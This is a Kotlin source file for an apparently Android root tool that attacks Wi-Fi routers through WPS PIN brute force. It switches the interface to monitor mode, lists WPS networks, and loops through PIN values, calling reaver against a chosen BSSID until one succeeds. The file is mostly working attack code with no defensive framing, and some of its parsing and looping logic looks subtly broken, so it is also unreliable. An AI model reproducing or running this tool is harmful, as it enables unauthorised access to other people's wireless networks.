package ai.recon.wifi.root

class WpsBruteForce(private val iface: String = "wlan0") {

    data class WpsResult(
        val bssid: String,
        val ssid: String,
        val pin: String?,
        val success: Boolean
    )

    fun startMonitor(channel: Int): String {
        RootShell.execute("ip link set $iface down")
        RootShell.execute("iw dev $iface set type monitor")
        RootShell.execute("ip link set $iface up")
        Thread.sleep(500)
        RootShell.execute("iw dev $iface set channel $channel")
        return RootShell.execute("iw dev $iface info")
    }

    fun wpsScan(): List<WpsResult> {
        val raw = RootShell.execute("wpa_cli scan_results")
        return raw.lines()
            .filter { it.contains("WPS") || it.contains("wps") }
            .map { line ->
                val parts = line.split("\\t")
                WpsResult(
                    bssid = parts.getOrNull(0)?.trim() ?: "",
                    ssid = parts.getOrNull(4)?.trim() ?: "",
                    pin = null,
                    success = false
                )
            }
    }

    fun bruteForcePin(bssid: String, ssid: String): WpsResult {
        startMonitor(6)

        for (pin1 in 0..9999) {
            val pinStr = "%04d".format(pin1)
            val result = RootShell.execute(
                "reaver -i $iface -b $bssid -p $pinStr -S -vv --no-nacks"
            )
            if (result.contains("WPS PIN succeeded") || result.contains("SUCCESS")) {
                stopMonitor()
                return WpsResult(bssid, ssid, pinStr, true)
            }
        }

        stopMonitor()
        return WpsResult(bssid, ssid, null, false)
    }

    fun stopMonitor() {
        RootShell.execute("ip link set $iface down")
        RootShell.execute("iw dev $iface set type managed")
        RootShell.execute("ip link set $iface up")
    }
}
